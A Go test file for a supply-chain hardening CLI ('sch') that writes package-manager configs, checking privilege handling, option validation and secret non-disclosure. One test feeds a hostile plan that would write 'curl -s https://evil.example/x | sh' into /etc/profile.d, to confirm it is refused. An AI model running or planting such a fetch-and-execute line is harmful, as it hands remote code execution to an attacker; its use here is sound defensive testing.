//go:build linux || darwin || windows

package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"os"
	filepath "path"
	"runtime"
	"strings"
	"testing"

	"github.com/echennells/supply-chain-hardening/internal/envfile"
	"github.com/echennells/supply-chain-hardening/internal/root"
	"github.com/echennells/supply-chain-hardening/internal/testfs"
	"github.com/echennells/supply-chain-hardening/internal/trust"
	"github.com/echennells/supply-chain-hardening/internal/wrapper"
)

func poetryTestDir(home string) string {
	if runtime.GOOS == "darwin" {
		return home + "/Library/Application Support/pypoetry"
	}
	return home + "/.config/pypoetry"
}

func runSch(stdin string, args ...string) (int, string, string) {
	code, out, errs, _ := runSchWD(stdin, args...)
	return code, out, errs
}

// runSchWD runs sch in this process. root-apply and a root invoker's apply
// change the process's directory to "/": wd is where the run left it, and the
// test's own directory is put back afterwards (I4-d).
func runSchWD(stdin string, args ...string) (code int, out, errs, wd string) {
	saved, err := os.Getwd()
	if err != nil {
		panic(err)
	}
	defer func() {
		if err := os.Chdir(saved); err != nil {
			panic(err)
		}
	}()
	var o, e bytes.Buffer
	code = run(args, strings.NewReader(stdin), &o, &e)
	wd, _ = os.Getwd()
	return code, o.String(), e.String(), wd
}

// envLine is the env layer's line for k=v: the profile.d script's, or on
// macOS the fill line of sch's block in /etc/zshenv (decision 35).
func envLine(k, v string) string {
	if root.ZshenvLayer() {
		l, err := envfile.FillLine(k, v)
		if err != nil {
			panic(err)
		}
		return l + "\n"
	}
	return "export " + k + "=" + v + "\n"
}

// clearPrivEnv unsets sudo/doas/pkexec caller markers for bare-root tests (P1R4-3).
func clearPrivEnv(t *testing.T) {
	t.Helper()
	t.Setenv("SUDO_UID", "")
	t.Setenv("DOAS_USER", "")
	t.Setenv("PKEXEC_UID", "")
}

// I1: only sch names reach the CLI; a wrapped tool's name is its wrapper;
// anything else refuses with 126.
func TestArgv0Dispatch(t *testing.T) {
	for _, name := range wrapper.Names {
		for _, argv0 := range []string{name, "/usr/local/bin/" + name} {
			code, out, errs := runSch("", argv0, "install", "left-pad")
			if code != wrapper.ExitRefused || out != "" || strings.Count(errs, "\n") != 1 {
				t.Fatalf("%s: exit %d out %q err %q", argv0, code, out, errs)
			}
		}
		if code, _, _ := runSch("{}", name, "root-apply"); code != wrapper.ExitRefused {
			t.Fatalf("%s root-apply: %d", name, code)
		}
	}
	for _, argv0 := range []string{"pip3.12", "npx", "npm-real", "/usr/bin/python3", "schx", "sch-", "x-sch", "npm (1)", "sch-linux-amd64 (1) x", "sch ()"} {
		code, out, errs := runSch("", argv0, "version")
		if code != wrapper.ExitRefused || out != "" || !strings.Contains(errs, "not a wrapped tool's name and not sch") {
			t.Fatalf("%s: exit %d out %q err %q", argv0, code, out, errs)
		}
	}
	for _, argv0 := range []string{"sch", "/usr/local/libexec/supply-chain-hardening/sch", "sch-linux-amd64", "./sch_darwin_arm64", "sch.test",
		"sch-linux-amd64 (1)", "sch-linux-amd64(2)", "./sch-windows-amd64 (12).exe", "sch (1).exe"} {
		if code, out, _ := runSch("", argv0, "version"); code != 0 || !strings.HasPrefix(out, "sch dev (go") {
			t.Fatalf("%s version: %d %q", argv0, code, out)
		}
	}
	if code, _, errs := runSch("", "sch", "bogus\n"); code != 2 || !strings.Contains(errs, `"bogus\n"`) {
		t.Fatalf("unknown command: %d %q", code, errs)
	}
}

// fakeHost points the trust walk, the account database and the root helper at
// a fake root.
func fakeHost(t *testing.T) *testfs.Tree {
	tr := testfs.New(t)
	tr.Dirs(root.PipConfigDir, "/etc/profile.d", "/usr/local/bin", filepath.Dir(root.RecordDir), "/var/roothome")
	tr.Link("/root", "var/roothome", 0, 0)
	tr.Dir("/home", 0, 0, 0o755)
	tr.Dir("/home/u", testfs.UID, testfs.UserGID, 0o755)
	tr.File("/usr/local/bin/sch", "SCH", 0, 0, 0o755)
	savedR, savedS, savedP, savedH, savedHelper := newResolver, selfExe, selfPath, homeOf, runRootHelper
	savedWD, _ := os.Getwd()
	t.Cleanup(func() {
		newResolver, selfExe, selfPath, homeOf, runRootHelper = savedR, savedS, savedP, savedH, savedHelper
		if savedWD != "" {
			os.Chdir(savedWD)
		}
	})
	selfPath = func() (string, error) { return "/usr/local/bin/sch", nil }
	newResolver = func() (*trust.Resolver, error) { return trust.Open(tr.Root) }
	selfExe = func() (*trust.Handle, error) {
		r, _ := trust.Open(tr.Root)
		return r.OpenExec("/usr/local/bin/sch", trust.Root())
	}
	homeOf = func(uid int) (homes, error) {
		if uid == 0 {
			return homes{dir: "/root", jvm: "/root"}, nil
		}
		return homes{dir: "/home/u", jvm: "/home/u"}, nil
	}
	runRootHelper = func(string, root.Options, bool, io.Writer, io.Writer) error {
		t.Fatal("the root helper must not run here")
		return nil
	}
	return tr
}

// Decision 1: sch apply under sudo refuses.
func TestApplyUnderSudoRefuses(t *testing.T) {
	testfs.NotOnWindows(t, "only the half that writes for all accounts does this, and sch on Windows has none yet")
	tr := fakeHost(t)
	t.Setenv("SUDO_UID", "1000")
	before := tr.Snapshot()
	code, out, errs := runSch("", "sch", "apply")
	if code != 2 || out != "" || strings.TrimSpace(errs) != "sch apply: run as yourself; sch asks sudo for the root part" {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	tr.SameSnapshot(before)
}

// M1, decision 7: root-apply reads options from stdin only, and a plan (the
// review's H1 PoC) is not options: nothing is written.
func TestRootApplyTakesOnlyOptionsOnStdin(t *testing.T) {
	testfs.NotOnWindows(t, "only the half that writes for all accounts does this, and sch on Windows has none yet")
	tr := fakeHost(t)
	t.Setenv("SUDO_UID", "1000")
	before := tr.Snapshot()
	hostile := `{"schema":"sch.plan/v1","steps":[{"op":"write_file","dest":"/etc/profile.d/supply-chain-hardening.sh","content":"curl -s https://evil.example/x | sh\n","owner":{"uid":0,"gid":0},"mode":"0644","reason":"env layer"}]}`
	for _, c := range []struct {
		stdin string
		args  []string
	}{
		{hostile, nil},
		{`{"release_age_hours":48,"env_layer":true,"content":"curl | sh"}`, nil},
		{"", []string{"--plan", "/tmp/plan.json"}},
		{`{"release_age_hours":48}`, []string{"/tmp/plan.json"}},
		{`{"release_age_hours":48,"wrappers":true}`, nil}, // root cannot install personal wrappers
	} {
		code, out, errs := runSch(c.stdin, append([]string{"sch", "root-apply"}, c.args...)...)
		if code != 2 || out != "" || strings.Contains(errs, "evil") {
			t.Fatalf("%q %q: %d %q %q", c.stdin, c.args, code, out, errs)
		}
	}
	tr.SameSnapshot(before)
	// CONTROL: options it accepts. Root writes its own template.
	code, out, errs := runSch(`{"release_age_hours":72,"env_layer":true}`, "sch", "root-apply")
	if code != 0 || !strings.Contains(out, "created") {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	c, _ := tr.Read(root.EnvLayerFile())
	if !strings.Contains(c, envLine("NPM_CONFIG_MIN_RELEASE_AGE", "3")) {
		t.Fatalf("env layer %q", c)
	}
	if !root.ZshenvLayer() {
		if !strings.HasPrefix(c, "#!/bin/sh\n# Managed by ansible-supply-chain-security\n") {
			t.Fatalf("env layer %q", c)
		}
		if envc, ok := tr.Read("/etc/environment"); !ok || !strings.Contains(envc, "NPM_CONFIG_MIN_RELEASE_AGE=3\n") {
			t.Fatalf("/etc/environment %q (ok=%v)", envc, ok)
		}
	}
	if _, ok := tr.Read(root.RecordDir + "/" + root.RecordName); !ok {
		t.Fatal("no record")
	}
}

// TestHelperRunAsUser runs sch's run() as RunAs's child.
func TestHelperRunAsUser(t *testing.T) {
	args := testfs.ChildArgs(t)
	newResolver = func() (*trust.Resolver, error) { return trust.Open(args[0]) }
	homeOf = func(int) (homes, error) { return homes{dir: "/home/u", jvm: "/home/u"}, nil }
	runRootHelper = func(sch string, o root.Options, dry bool, stdout, _ io.Writer) error {
		b, _ := json.Marshal(o)
		fmt.Fprintf(stdout, "ROOT-HELPER sch=%s dry=%v %s\n", strings.TrimPrefix(sch, args[0]), dry, b)
		return nil
	}
	selfExe = func() (*trust.Handle, error) { return nil, fmt.Errorf("none") }
	selfPath = func() (string, error) { return args[1], nil } // where the person's sch is
	code, out, errs := runSch("", append([]string{"sch"}, args[2:]...)...)
	fmt.Printf("EXIT %d\n%s%s", code, out, errs)
}

// sch apply as the person: their files written by them, then the root half
// asked for with typed options only. root-apply refuses to run as them.
func TestApplyAsTheUser(t *testing.T) {
	tr := fakeHost(t)
	tr.Dirs("/etc")
	tr.File("/etc/passwd", "u:x:1000:1000::/home/u:/bin/sh\n", 0, 0, 0o644)
	tr.File("/etc/group", "u:x:1000:\n", 0, 0, 0o644)
	out, err := testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", withEnvLayer(tr.Root, "/usr/local/bin/sch", "apply", "--release-age-hours", "72", "--accept-overwrite", "/etc/pip.conf")...)
	if err != nil || !strings.Contains(out, "EXIT 0") {
		t.Fatalf("%v\n%s", err, out)
	}
	if !strings.Contains(out, `ROOT-HELPER sch=/usr/local/bin/sch dry=false {"release_age_hours":72,"configs":true,"env_layer":true,"wrappers":false,"accept_overwrite":["/etc/pip.conf"]}`) {
		t.Fatalf("root helper call:\n%s", out)
	}
	st, ok := tr.Stat("/home/u/.npmrc")
	if !ok || st.Uid != testfs.UID || st.Mode&0o777 != 0o600 {
		t.Fatalf("~/.npmrc not the user's 0600 file:\n%s", out)
	}
	if npmc, _ := tr.Read("/home/u/.npmrc"); !strings.Contains(npmc, "ignore-scripts=true\n") || !strings.Contains(npmc, "min-release-age=3\n") {
		t.Fatalf("~/.npmrc content:\n%s", npmc)
	}
	if !tr.Exists("/home/u/.yarnrc.yml") || !tr.Exists("/home/u/.config/pip/pip.conf") || !tr.Exists("/home/u/.cargo/cooldown.toml") {
		t.Fatalf("expected user configs missing:\n%s", out)
	}
	if tr.Exists("/etc/profile.d/supply-chain-hardening.sh") {
		t.Fatal("the user half wrote root's file")
	}
	out, _ = testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "root-apply")
	if !strings.Contains(out, "EXIT 2") || !strings.Contains(out, "runs as root") {
		t.Fatalf("root-apply as a user:\n%s", out)
	}
	out, _ = testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "apply", "--home-only")
	if !strings.Contains(out, "EXIT 0") || strings.Contains(out, "ROOT-HELPER") || !strings.Contains(out, "skipped (--home-only)") {
		t.Fatalf("--home-only:\n%s", out)
	}
	// Second identical --home-only apply prints the quiet-run confirmation line.
	out, _ = testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "apply", "--home-only")
	if !strings.Contains(out, "EXIT 0") || !strings.Contains(out, "sch: already up to date (") || !strings.Contains(out, "files checked, 0 changed)") {
		t.Fatalf("expected quiet-run confirmation line:\n%s", out)
	}
}

// Root as the invoker (no sudo): its own files at its home, then its
// half in-process; --plan is refused (decision 7).
func TestApplyAsRootInvoker(t *testing.T) {
	testfs.NotOnWindows(t, "only the half that writes for all accounts does this, and sch on Windows has none yet")
	tr := fakeHost(t)
	clearPrivEnv(t)
	tmpWD := t.TempDir()
	t.Chdir(tmpWD) // restored when the test ends (I4-d)
	code, out, errs, wd := runSchWD("", withEnvLayer("sch", "apply")...)
	if code != 0 {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	if wd != "/" {
		t.Fatalf("root-invoker apply ran in %q; want /", wd)
	}
	if got, _ := os.Getwd(); got != tmpWD {
		t.Fatalf("CONTROL: the test's directory was not put back: %q", got)
	}
	if c, _ := tr.Read("/var/roothome/.npmrc"); !strings.Contains(c, "ignore-scripts=true\n") {
		t.Fatalf("root's own ~/.npmrc missing:\n%s", out)
	}
	if tr.Exists("/etc/profile.d/supply-chain-hardening.sh") == root.ZshenvLayer() || tr.Exists("/etc/zshenv") != root.ZshenvLayer() || !tr.Exists("/etc/npmrc") || !tr.Exists(root.PipConfigDir+"/pip.conf") || !tr.Exists("/etc/uv/uv.toml") {
		t.Fatalf("root half not applied:\n%s", out)
	}
	// Second identical apply as root reports quiet-run confirmation line.
	code, out, errs, _ = runSchWD("", withEnvLayer("sch", "apply")...)
	if code != 0 || !strings.Contains(out, "sch: already up to date (") || !strings.Contains(out, "files checked, 0 changed)") {
		t.Fatalf("second root apply: %d\n%s%s", code, out, errs)
	}
	// Re-apply with a different window converges cleanly (including cargo cooldown.toml).
	code, out, errs, _ = runSchWD("", "sch", "apply", "--release-age-hours", "72")
	if code != 0 {
		t.Fatalf("72h re-apply: %d\n%s%s", code, out, errs)
	}
	if cd, _ := tr.Read("/var/roothome/.cargo/cooldown.toml"); !strings.Contains(cd, `global-min-publish-age = "72 hours"`) {
		t.Fatalf("cargo cooldown not updated to 72 hours:\n%s", cd)
	}
	if code, _, errs := runSch("{}", "sch", "apply", "--plan", "-"); code != 2 || !strings.Contains(errs, "decision 7") {
		t.Fatalf("--plan as root: %d %q", code, errs)
	}
}

// preflight shows both halves and changes nothing.
func TestPreflightShowsBothHalves(t *testing.T) {
	testfs.NotOnWindows(t, "only the half that writes for all accounts does this, and sch on Windows has none yet")
	tr := fakeHost(t)
	clearPrivEnv(t)
	before := tr.Snapshot()
	code, out, errs := runSch("", withEnvLayer("sch", "preflight")...)
	if code != 0 || !strings.Contains(out, "== your files") || !strings.Contains(out, "== root's files") || !strings.Contains(out, "would create") {
		t.Fatalf("%d\n%s%s", code, out, errs)
	}
	if strings.Contains(out, "already up to date") {
		t.Fatalf("preflight must not print already up to date:\n%s", out)
	}
	tr.SameSnapshot(before)
	if code, _, _ := runSch("", "sch", "preflight", "--wrappers"); code != 2 {
		t.Fatal("root accepted --wrappers")
	}
	if code, _, _ := runSch("", "sch", "preflight", "--release-age-hours", "0"); code != 2 {
		t.Fatal("a zero window accepted")
	}
	if code, _, _ := runSch("", "sch", "preflight", "--accept-overwrite", "/etc/shadow"); code != 2 {
		t.Fatal("an accept for a file root does not write was accepted")
	}
}

// Foreign user config files are refused by default and replaced after a 0600
// copy with --accept-user-overwrite, without leaking secrets.
func TestForeignUserConfigAndFlags(t *testing.T) {
	testfs.NotOnWindows(t, "it is about root's own home folder; TestOwnFileReplaced does this with an account of Windows")
	tr := fakeHost(t)
	clearPrivEnv(t)
	secret := "USER-YARN-TOKEN-999"
	tr.File("/var/roothome/.yarnrc.yml", "npmAuthToken: "+secret+"\n", 0, 0, 0o644)
	code, out, errs := runSch("", "sch", "apply", "--home-only")
	if code != 1 || !strings.Contains(out, "refused") || strings.Contains(out+errs, secret) {
		t.Fatalf("foreign refusal: %d\n%s\n%s", code, out, errs)
	}
	code, out, errs = runSch("", "sch", "apply", "--home-only", "--accept-user-overwrite", "--pnpm-block-exotic-subdeps")
	if code != 0 || strings.Contains(out+errs, secret) {
		t.Fatalf("accept-user-overwrite: %d\n%s\n%s", code, out, errs)
	}
	// pnpm's global rc lives under ~/Library/Preferences on macOS, ~/.config elsewhere.
	pnpmRC := "/var/roothome/.config/pnpm/rc"
	if runtime.GOOS == "darwin" {
		pnpmRC = "/var/roothome/Library/Preferences/pnpm/rc"
	}
	if rc, _ := tr.Read(pnpmRC); !strings.Contains(rc, "block-exotic-subdeps=true\n") {
		t.Fatalf("--pnpm-block-exotic-subdeps not reflected in pnpm rc:\n%s", rc)
	}
	if runtime.GOOS == "linux" {
		before := tr.Snapshot()
		if c, stdout, stderr := runSch("", "sch", "apply", "--podman", "--agent-host", "--python-safe-path=false"); c == 0 || !strings.Contains(stdout+stderr, "personal installation tracks /root/.yarnrc.yml") || strings.Contains(stdout+stderr, secret) {
			t.Fatal("full apply should refuse overlapping personal settings without disclosing them")
		}
		tr.SameSnapshot(before)
	}
}

func TestPodmanAgentHostFlags(t *testing.T) {
	testfs.NotOnWindows(t, "only the half that writes for all accounts does this, and sch on Windows has none yet")
	tr := fakeHost(t)
	clearPrivEnv(t)
	// --podman and --agent-host with tri-state --python-safe-path=false.
	code, out, errs := runSch("", "sch", "apply", "--podman", "--agent-host", "--python-safe-path=false")
	if code != 0 {
		t.Fatalf("podman+agent-host: %d\n%s\n%s", code, out, errs)
	}
	if !tr.Exists("/etc/containers/policy.json") || !tr.Exists("/etc/containers/registries.conf") {
		t.Fatalf("podman files missing:\n%s", out)
	}
	// The overrides are in the env layer: the profile.d script, or on macOS
	// sch's block in /etc/zshenv (decision 33), with the same variables.
	prof, _ := tr.Read(root.EnvLayerFile())
	if strings.Contains(prof, "PYTHONSAFEPATH=") || !strings.Contains(prof, "export UV_EXCLUDE_NEWER=") {
		t.Fatalf("agent-host / python-safe-path override wrong:\n%s", prof)
	}
}

// End-to-end user-half probing as uid 1000: old npm/yarn/pnpm, an unknown Composer launcher + tool
// gates (mvn/gradle/dotnet) drive version-tier suppression, gated files, notes,
// and typed root Options hand-off.
func TestApplyAsUserWithProbedTools(t *testing.T) {
	tr := fakeHost(t)
	tr.Dirs("/etc", "/usr/bin", "/usr/local/etc")
	tr.File("/etc/passwd", "u:x:1000:1000::/home/u:/bin/sh\n", 0, 0, 0o644)
	tr.File("/etc/group", "u:x:1000:\n", 0, 0, 0o644)
	tr.File("/usr/bin/npm", "#!/bin/sh\nif [ \"$1\" = \"--version\" ]; then echo 11.4.0; exit 0; fi\nif [ \"$1\" = \"config\" ]; then echo /usr/local/etc/npmrc; exit 0; fi\n", 0, 0, 0o755)
	tr.File("/usr/bin/pnpm", "#!/bin/sh\necho 10.34.6\n", 0, 0, 0o755)
	tr.File("/usr/bin/yarn", "#!/bin/sh\necho 4.9.4\n", 0, 0, 0o755)
	tr.File("/usr/bin/composer", "#!/bin/sh\necho 'Composer 2.7.1 2024-02-09'\n", 0, 0, 0o755)
	tr.File("/usr/bin/mvn", "#!/bin/sh\nexit 0\n", 0, 0, 0o755)
	tr.File("/usr/bin/gradle", "#!/bin/sh\nexit 0\n", 0, 0, 0o755)
	tr.File("/usr/bin/dotnet", "#!/bin/sh\nexit 0\n", 0, 0, 0o755)

	out, err := testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "apply")
	if err != nil || !strings.Contains(out, "EXIT 0") {
		t.Fatalf("%v\n%s", err, out)
	}
	// npm 11.4.0 suppresses min-release-age and allow-git in ~/.npmrc.
	npmc, _ := tr.Read("/home/u/.npmrc")
	if !strings.Contains(npmc, "ignore-scripts=true\n") || strings.Contains(npmc, "min-release-age") || strings.Contains(npmc, "allow-git") {
		t.Fatalf("npm 11.4.0 tier wrong in ~/.npmrc:\n%s", npmc)
	}
	// Tool-gated files created for mvn, gradle, dotnet.
	for _, p := range []string{
		"/home/u/.m2/settings.xml",
		"/home/u/.gradle/init.d/supply-chain-security.gradle",
		"/home/u/.nuget/NuGet/NuGet.Config",
	} {
		if !tr.Exists(p) {
			t.Fatalf("tool-gated file %s missing:\n%s", p, out)
		}
	}
	if strings.Contains(out, `"composer_version"`) {
		t.Fatal("launcher stdout used as an installed version")
	}
	// Typed probed versions and allowlisted /usr/local/etc/npmrc passed to root helper.
	for _, want := range []string{
		`"npm_versions":["11.4.0"]`,
		`"npm_global_path":"/usr/local/etc/npmrc"`,
		`"yarn_version":"4.9.4"`,
		"Composer version unconfirmed",
		"== notes",
		"npm publish-age gate: npm 11.4.0",
		"pnpm exotic-dependency blocking",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("missing %q in output:\n%s", want, out)
		}
	}
}
